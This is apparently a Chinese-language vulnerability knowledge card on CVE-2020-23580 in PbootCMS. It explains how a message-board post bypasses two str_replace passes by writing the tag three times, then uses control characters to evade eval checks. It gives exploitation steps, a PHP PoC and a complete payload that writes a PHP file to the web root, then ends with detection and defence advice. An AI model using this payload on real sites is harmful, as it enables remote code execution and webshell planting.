---
id: web-php-rce-pbootcms-message-iflabel-doublewrite-eval-checks-bypass
title: PbootCMS 留言板存储型模板注入：pboot:if 双写绕过 str_replace + 控制字符绕过 eval 安全检查写 WebShell（CVE-2020-23580）
type: scenario
domain: web
path: web/php/rce
technique: pbootcms-message-iflabel-doublewrite-control-char-bypass
aliases:
- PBootCMS 留言板 RCE
- CVE-2020-23580
- pboot:if 双写绕过
- str_replace 双写
- 控制字符绕过 function_exists
- fputs fopen 写 webshell
tags:
- php
- pbootcms
- cms
- rce
- template-injection
- stored-injection
- str-replace-bypass
- control-character
- function-exists-bypass
- webshell
- message-board
cve:
- CVE-2020-23580
severity: critical
confidence: medium
affected_versions: PbootCMS 2.0.8（原文概述声明；原文作者复现分析认为实际疑似 2.0.7，2.0.8 引入 preg_replace_r 递归清除）
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V828
  verified_at: '2026-11-15T19:09:18+08:00'
  notes: 已对照原文全文与39张图逐张核对：2.0.8/2.0.7 差异图(图05/06)确认 2.0.8 用 preg_replace_r、2.0.7 用 str_replace；留言环节两次 str_replace(MessageController 对每个字段一次、Model::insert 在 $M!='admin' 时对 SQL 再一次，图27)与三写还原(图23/24)、parserIfLabel pattern/eval(图06/07/33/35)、function_exists+^eval$ 检查与控制字符绕过(图32/34)、黑名单(图07/36)、后台展示开关(图20/21/22)、payload 入库(图29/37)、/info.php phpinfo(图38)、2.0.9 更新说明(图39)均一致。修正一处：原稿『2.0.8 补充 ^eval$ 匹配』与差异图相反(2.0.7 含该匹配、2.0.8 侧仅 function_exists)，已改为修复依赖留言侧 preg_replace_r 的表述。affected_versions 已按原文声明+作者疑似 2.0.7 标注。dedup 与 iflabel-dynamic(V3.1.2 前台参数注入)、backend-siteinfo 均非同链。未在本机复现。
---

# 一句话结论

PbootCMS 留言板的留言内容入库前会被 `str_replace('pboot:if','')` 处理两次（MessageController::index 与 Model::insert），把标签写三遍（`pbootpbootpboot:if:if:if`）即可在入库后还原成真正的 `{pboot:if(...)}`；管理员把该留言设为展示后，前台留言板渲染时 `ParserController::parserIfLabel()` 会把标签内表达式拼进 `eval('if(...)')`，在函数名与括号之间插入控制字符 `\x01` 可绕过 `function_exists` 检查，再用黑名单之外的 `fputs(fopen(...))` 与 `chr()` 拼接写入 `info.php`，形成存储型前台 RCE。

# 原理

- **两次 str_replace 与三写还原**：留言提交时，`MessageController::index()` 对每个字段执行一次 `str_replace('pboot:if','',$field_data)`；写入数据库时 `Model::insert()` 在非 admin 用户下再执行一次同样的替换。`str_replace` 只做一遍、不递归，因此 `pbootpbootpboot:if:if:if` 经过两次替换后恰好变成 `pboot:if`，而普通写法会被彻底删掉。数据库里最终保存的是 `{pboot:if(表达式)}yyy{/pboot:if}`。
- **渲染链**：留言板页面由 `IndexController::getAbout()` 等入口渲染，经 `ParserController::parserAfter()` 调用 `parserIfLabel($content)`；后者用 `/\{pboot:if\(([^}^\$]+)\)\}([\s\S]*?)\{\/pboot:if\}/` 提取表达式，再执行 `eval('if(' . $matches[1][$i] . '){$flag="if";}else{$flag="else";}')`。留言内容被当作模板标签解析，而不是转义后输出。
- **为什么需要管理员展示**：新留言默认不在前台显示，只有管理员在后台把留言切换为「显示」后才会进入渲染列表；因此这是「存储 + 人工审核」组合下的 RCE，攻击者先投递、等待审核通过。
- **第一道检查（函数名）**：`preg_match_all('/([\w]+)([\\\s]+)?\(/i', $expr, $m)` 取每个 `(` 前的词作为函数名，若 `function_exists($value)` 或匹配 `^eval$` 且不在白名单（`date/in_array/explode/implode`）则置 `$danger=true`。控制字符 `\x01` 不属于 `[\w]` 也不属于 `[\\\s]`，正则匹配不到函数名；而 PHP 允许函数名与 `(` 之间存在空白类字符，`fopen\x01(` 仍能正常执行。
- **第二道检查（字符串黑名单）**：正则拦截 `$_GET[`、`$_POST[`、`$_REQUEST[`、`$_COOKIE[`、`$_SESSION[`、`file_put_contents`、`fwrite`、`phpinfo`、`base64_decode`、反引号、`shell_exec`、`eval`、`system`、`exec`、`passthru`。但黑名单只做字面匹配：`fputs`/`fopen`/`chr`/`assert` 都不在其中；用 `chr(112).chr(104)...` 在 eval 时拼出 `phpinfo`，用 `fputs(fopen("info.php","w"), ...)` 写文件，均不触发黑名单。
- **为什么能落地执行**：`eval` 是 CMS 自身解析模板的 sink，表达式求值时执行的是真实 PHP；文件路径相对 Web 根目录，写出的 `info.php` 可直接访问，形成完整 RCE。
- **修复思路**：2.0.8 在留言字段处理上引入 `preg_replace_r()`（`while (preg_match(...)) preg_replace(...)` 递归清除）使多写无法存活；对比图显示 2.0.7 的函数检查为 `(function_exists($value) || preg_match('/^eval$/i', $value))`，2.0.8 侧只剩 `function_exists`（`^eval$` 匹配被移除）。2.0.9 更新说明提到「系统安全问题修复」，但未明确对应该漏洞。

# 触发条件

- 目标为存在该逻辑的 PbootCMS（原文声明 2.0.8、实际疑似 2.0.7）；留言功能开启（`message_status` 不为 `0`）。
- 攻击者可匿名提交留言并完成验证码；留言内容可进入数据库。
- 管理员会在后台把该留言切换为「显示」（社工或批量审核场景）。
- 前台留言板页面会经 `parserAfter()/parserIfLabel()` 渲染；PHP 未禁用 `eval` 相关模板解析，Web 进程对站点目录有写权限。

# 利用步骤

1. 构造表达式：函数名后用 `\x01` 断开，例如 `fputs\x01(fopen\x01("info.php","w"),"<?php ".chr\x01(112).chr\x01(104).chr\x01(112).chr\x01(105).chr\x01(110).chr\x01(102).chr\x01(111)."\x01();?>")`；`chr` 数字依次为 `phpinfo`，避免出现被拦截的字面量。
2. 把表达式包进标签并三写：`{pbootpbootpboot:if:if:if(<表达式>)}yyy{/pbootpbootpboot:if:if:if}`，作为留言 `content` 字段提交（其余字段填正常值，过验证码）。
3. 确认入库结果：两次 `str_replace` 后数据库内容应为 `{pboot:if(<表达式>)}yyy{/pboot:if}`；若提交者是管理员，`Model::insert` 的第二次替换会跳过，需要相应减少重复次数。
4. 管理员在后台把该留言切换为「显示」。
5. 访问留言板前台页面触发 `parserIfLabel()` 的 `eval`，`fputs(fopen())` 在 Web 根目录写入 `info.php`。
6. 访问 `/info.php` 得到 phpinfo/webshell；可替换为更强载荷。

# PoC

```php
// 第一道检查绕过验证：函数名与 ( 之间插入 \x01，正则 ([\\w]+)([\\s]+)?\\( 不匹配
$danger = 0;
$white_fun = array('date', 'in_array', 'explode', 'implode');
$matches = 'fopen' . chr(01) . '(';
if (preg_match_all('/([\w]+)([\\\s]+)?\(/i', $matches, $m)) {
    foreach ($m[1] as $value) {
        if ((function_exists($value) || preg_match('/^eval$/i', $value)) && !in_array($value, $white_fun)) {
            $danger = 1;
            break;
        }
    }
}
echo $danger; // 0：function_exists 检查被绕过
```

```text
# 最终留言内容模板（URL 编码后放入 content 字段）
{pbootpbootpboot:if:if:if(fputs<0x01>(fopen<0x01>("info.php","w"),"<?php ".chr<0x01>(112).chr<0x01>(104).chr<0x01>(112).chr<0x01>(105).chr<0x01>(110).chr<0x01>(102).chr<0x01>(111).<0x01>"();?>"))}yyy{/pbootpbootpboot:if:if:if}
```

`<0x01>` 表示实际控制字符 `\x01`。未在本机复现；原文以 phpinfo 页面作为写文件成功的验证。

# 变体与关联

- 同 sink 不同入口：[[web-php-rce-pbootcms-iflabel-dynamic-function-waf-rasp-bypass]] 从前台参数 `?a=}{pboot:if(...)}` 注入并用三元字符串拼接函数名绕过 WAF/RASP（V3.1.2）；本卡是留言板存储注入 + 双写绕过 str_replace + 控制字符绕过应用内检查（2.0.7/2.0.8），入口、版本与绕过对象均不同。
- 同类模板标签 eval：[[web-generic-ssti-maccms-ifex-template-tag-eval-injection]]。
- 双写/替换绕过思路：[[web-php-rce-dedecms-template-tag-source-substr-replace-waf-bypass]]。
- 同 CMS 其他 RCE：[[web-php-rce-pbootcms-html-cache-poisoning-rce]]（缓存投毒）、[[web-php-rce-pbootcms-backend-siteinfo-copy-webshell]]（后台站点信息）。
- 变体：控制字符可换 `\x00`-`\x20` 内其他字节；函数名也可用变量函数/字符串拼接；写文件可换成 `assert`、`popen` 等黑名单外函数；若审核流程自动展示，则无需人工交互。

# 检测与防御

- 升级 PbootCMS 到包含 `preg_replace_r` 的版本并跟踪后续安全更新；生产环境避免让留言内容进入模板解析器。
- 输入侧检测留言中的 `pboot:` 片段、`pbootpboot` 嵌套、多次替换后成形的 `{pboot:if}`、函数名与 `(` 之间的 0x00-0x20 控制字符、`chr(` 拼接与 `fputs`/`fopen`/`assert` 等黑名单外函数。
- WAF 先做控制字符/多层编码归一化与递归替换还原，再做模板标签和函数调用检测。
- PHP 侧 `disable_functions` 覆盖 `fputs`/`fopen`/`assert`/`putenv` 等写文件与执行函数，`open_basedir` 限制站点目录，Web 进程最小权限；监控 Web 根目录下新增的 `.php` 文件。
- 后台审核不要把不可信留言直接设为展示；留言输出应做 HTML 转义而非模板解析。
